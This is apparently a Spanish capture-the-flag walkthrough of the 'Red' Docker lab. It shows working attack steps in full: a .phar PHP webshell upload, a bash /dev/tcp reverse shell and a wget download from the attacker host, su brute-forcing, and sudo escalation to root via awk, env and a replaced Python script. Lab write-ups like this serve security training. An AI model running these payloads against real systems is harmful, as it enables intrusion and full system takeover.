# Red

**Dificultad:** Fácil

### Reconocimiento

Empezamos comprobando conectividad con la máquina objetivo:

```bash
ping -c 1 172.17.0.2
```

Lanzamos un escaneo completo de puertos:

```bash
sudo nmap -p- -sS --min-rate 1000 -n -vvv -Pn 172.17.0.2 -oG allPorts
```

Resultado relevante:

```
21/tcp open  ftp
80/tcp open  http
```

Enumeramos versiones y scripts básicos:

```bash
sudo nmap -p21,80 -sCV 172.17.0.2 -oN targeted
```

Hallazgos:

```
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-r--r--r--    1 65534    65534          33 Sep 12  2024 anon.txt

80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

También identificamos la web con `whatweb`:

```bash
whatweb -v http://172.17.0.2:80
```

La web mostraba la página por defecto de Apache en Ubuntu.

#### FTP anónimo

El servidor FTP permitía login anónimo. Nos conectamos y descargamos `anon.txt`:

```bash
ftp 172.17.0.2
```

```
Name: anonymous
Password: [vacío]
```

```ftp
ls
get anon.txt
quit
```

El contenido del archivo era:

```bash
cat anon.txt
```

```
53dd9c6005f3cdfc5a69c5c07388016d
```

Es un hash de 32 caracteres hexadecimales, con pinta de MD5.

#### Enumeración web

Lanzamos `ffuf` contra el servidor web. En la primera pasada había mucho ruido porque la página por defecto devolvía siempre un tamaño de `11008` bytes. Para filtrarlo:

```bash
ffuf -c -u "http://172.17.0.2/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt \
  -e .php,.py,.html,.txt,.bak,.zip,.json \
  -fs 11008
```

Rutas interesantes encontradas:

```
uploads                 [Status: 301]
server-status           [Status: 403]
file_upload.php         [Status: 200]
```

El punto clave era `file_upload.php`, un formulario de subida de archivos, y el directorio `uploads/`, donde probablemente se guardaban los archivos subidos.

***

### Explotación

Accedemos a:

```
http://172.17.0.2/file_upload.php
```

El formulario permitía subir un archivo. La idea es subir una webshell PHP. Como el nombre del reto es **File**, se probó una extensión alternativa para saltar el filtro. En este caso funcionó `.phar`.

Primero creamos la webshell. Es importante usar comillas simples o un heredoc para que `$_GET['cmd']` no sea interpretado por la shell local:

```bash
cat > test.phar <<'EOF'
<?php system($_GET['cmd']); ?>
EOF
```

Comprobamos el contenido:

```bash
cat test.phar
```

```php
<?php system($_GET['cmd']); ?>
```

Subimos el archivo. El formulario hacía la petición a `/subir_archivo.php` con los campos `archivo` y `submit`:

```bash
curl -i \
  -F 'archivo=@test.phar;type=application/x-httpd-php-source' \
  -F 'submit=Subir archivo' \
  http://172.17.0.2/subir_archivo.php
```

Respuesta del servidor:

```
El archivo test.phar ha sido subido con exito.
```

El archivo quedó accesible en:

```
http://172.17.0.2/uploads/test.phar
```

Probamos ejecución de comandos:

```bash
curl 'http://172.17.0.2/uploads/test.phar?cmd=id'
```

Resultado:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Con esto confirmamos **RCE** como el usuario `www-data`.

#### Reverse shell

Para obtener una shell interactiva, ponemos un listener en nuestra máquina:

```bash
nc -lvnp 4444
```

Y desde la webshell lanzamos una reverse shell hacia nuestra IP. En este caso, la IP del atacante dentro del entorno Docker era `172.17.0.1`:

```bash
curl "http://172.17.0.2/uploads/test.phar?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/172.17.0.1/4444+0>%261'"
```

En el listener recibimos la conexión:

```
Connection received on 172.17.0.2 60450
www-data@8e37972c1cb3:/var/www/html/uploads$
```

La shell inicial no tiene TTY. Para estabilizarla:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Suspendemos el listener con `Ctrl+Z` y en nuestra terminal local ejecutamos:

```bash
stty raw -echo; fg
```

De vuelta en la shell remota:

```bash
export TERM=xterm-256color
stty rows 48 cols 190
```

Comprobamos el usuario:

```bash
id
whoami
pwd
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
/var/www/html/uploads
```

#### Resumen del bypass

* El formulario de subida no bloqueaba correctamente la extensión `.phar`.
* Apache interpretaba el archivo subido en `/uploads/` como PHP.
* La webshell permitía ejecutar comandos mediante el parámetro `cmd`.
* El `Content-Type` usado fue `application/x-httpd-php-source`, aunque lo importante fue la extensión y que el servidor ejecutase el archivo.

***

### Escalada de privilegios

#### Enumeración inicial

Desde la shell como `www-data` revisamos los usuarios con home:

```bash
cat /etc/passwd | grep "/home"
```

```
fernando:x:1000:1000::/home/fernando:/bin/bash
mario:x:1001:1001::/home/mario:/bin/bash
julen:x:1002:1002::/home/julen:/bin/bash
iker:x:1003:1003::/home/iker:/bin/bash
```

Los intentos manuales de `su` con contraseñas triviales fallaron:

```bash
su fernando
su mario
su julen
su iker
```

```
su: Authentication failure
```

#### Fuerza bruta de `su` con `suBF.sh`

Para agilizar la búsqueda de credenciales, nos descargamos desde nuestra máquina un script de fuerza bruta de `su` y un diccionario de contraseñas comunes:

```bash
wget 172.17.0.1:8000/suBF.sh
wget 172.17.0.1:8000/top12000.txt
```

Creamos un archivo con los usuarios objetivo:

```bash
echo -e "fernando\nmario\njulen\niker" > users.txt
```

Damos permisos de ejecución y lanzamos el script:

```bash
chmod u+x suBF.sh
./suBF.sh -U users.txt -w top12000.txt
```

Resultado:

```
[+] Bruteforcing fernando...
  You can login as fernando using password: chocolate
[+] Bruteforcing mario...
  You can login as mario using password: password123
[+] Bruteforcing julen...
[+] Bruteforcing iker...
  Wordlist exhausted
```

Credenciales obtenidas:

```
fernando : chocolate
mario    : password123
```

#### fernando → mario

Nos autenticamos como `fernando`:

```bash
su fernando
```

```
Password: chocolate
```

Desde `fernando` saltamos a `mario` con la contraseña encontrada:

```bash
su mario
```

```
Password: password123
```

```
mario@8e37972c1cb3:/home/fernando$
```

Comprobamos identidad:

```bash
id
```

```
uid=1001(mario) gid=1001(mario) groups=1001(mario)
```

#### mario → julen

Revisamos los privilegios `sudo` de `mario`:

```bash
sudo -l
```

```
User mario may run the following commands on 8e37972c1cb3:
    (julen) NOPASSWD: /usr/bin/awk
```

`awk` permite ejecutar comandos del sistema mediante `system()`, por lo que podemos usarlo para lanzar una shell como `julen`:

```bash
sudo -u julen awk 'BEGIN { system("/bin/bash") }'
```

```
julen@8e37972c1cb3:/home/fernando$
```

```bash
id
```

```
uid=1002(julen) gid=1002(julen) groups=1002(julen)
```

#### julen → iker

Revisamos los privilegios `sudo` de `julen`:

```bash
sudo -l
```

```
User julen may run the following commands on 8e37972c1cb3:
    (iker) NOPASSWD: /usr/bin/env
```

`env` permite ejecutar un binario arbitrario, por lo que lanzamos una shell como `iker`:

```bash
sudo -u iker env /bin/sh
```

```bash
id
```

```
uid=1003(iker) gid=1003(iker) groups=1003(iker)
```

#### iker → root

Revisamos los privilegios `sudo` de `iker`:

```bash
sudo -l
```

```
User iker may run the following commands on 8e37972c1cb3:
    (ALL) NOPASSWD: /usr/bin/python3 /home/iker/geo_ip.py
```

El script `geo_ip.py` es propiedad de `root` y no es escribible por `iker`:

```bash
ls -la /home/iker/
```

```
-rw-r--r-- 1 root root 178 Sep 12  2024 geo_ip.py
```

Sin embargo, el directorio `/home/iker` **sí pertenece a `iker`**:

```
drwxrwx--- 1 iker iker 4096 Nov 26  2024 .
```

Esto permite borrar el archivo original y crear uno nuevo con contenido malicioso:

```bash
rm /home/iker/geo_ip.py
echo 'import os; os.system("/bin/bash")' > /home/iker/geo_ip.py
```

Ejecutamos el script con `sudo` (que se ejecuta como `root`):

```bash
sudo /usr/bin/python3 /home/iker/geo_ip.py
```

```
root@8e37972c1cb3:/home/iker# whoami
root
```

¡Somos **root**!
